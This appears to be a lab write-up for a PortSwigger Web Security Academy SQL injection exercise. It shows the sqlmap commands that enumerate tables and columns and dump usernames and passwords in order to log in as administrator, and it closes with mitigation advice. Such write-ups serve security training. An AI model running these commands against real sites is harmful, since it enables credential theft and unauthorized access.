# PortSwigger Lab: Listing Database Contents on non-Oracle Databases (SQLmap)

## Challenge Description
- **Platform:** PortSwigger Web Security Academy
- **Category:** SQL Injection
- **Difficulty:** Practitioner
- **Objective:** Determine the name of the table containing usernames and passwords, retrieve its contents, and log in as the administrator user.

## Vulnerability Analysis
The application contains a UNION-based SQL injection vulnerability in the product category filter parameter (`category`). The back-end DBMS was identified as PostgreSQL. The database structure (table and column names) is randomized to prevent guessing. Therefore, the exploitation requires step-by-step enumeration of the database schema to find the target table, its columns, and finally the user credentials.

## Exploitation Steps
The exploitation was fully automated using sqlmap. The session cookie was provided directly in the command line to maintain the application state.
1. **Database Enumeration:** Sqlmap was instructed to list all available tables. The output revealed a custom table named `users_jkdevs`.
   ```bash
   sqlmap -u "https://<LAB_URL>/filter?category=Food+%26+Drink" --cookie="session=<SESSION>" --batch --tables
   ```
2. **Column Enumeration:** The next step was to find the column names within the target table. The output revealed three columns: `email`, `password_xwkpqk`, and `username_mtdlmq`.
   ```bash
   sqlmap -u "https://<LAB_URL>/filter?category=Food+%26+Drink" --cookie="session=<SESSION>" --batch -T users_jkdevs --columns
   ```
3. **Data Extraction:** Finally, sqlmap was instructed to dump the data only from the identified username and password columns.
   ```bash
   sqlmap -u "https://<LAB_URL>/filter?category=Food+%26+Drink" --cookie="session=<SESSION>" --batch -T users_jkdevs -C username_mtdlmq,password_xwkpqk --dump
   ```
4. **Account Takeover:** The extracted credentials were used to log in successfully as the administrator user.

## Evidence

### Table Enumeration
![Table Enumeration](/sqlmap/screenshots/03-table-enumeration.png)

### Column Enumeration
![Column Enumeration](/sqlmap/screenshots/04-column-enumeration.png)

### Data Dump
![Data Dump](/sqlmap/screenshots/05-data-dump.png)

### Lab Solved
![Lab Solved](/sqlmap/screenshots/06-lab-solved.png)

## Mitigation
To prevent SQL injection, the application must avoid concatenating user input into the SQL statement text.
1. **Parameterized Queries:** Use Prepared Statements for all database interactions, ensuring user input is treated strictly as data, not executable code.
2. **Principle of Least Privilege:** Restrict the database user's permissions to only the necessary tables and operations.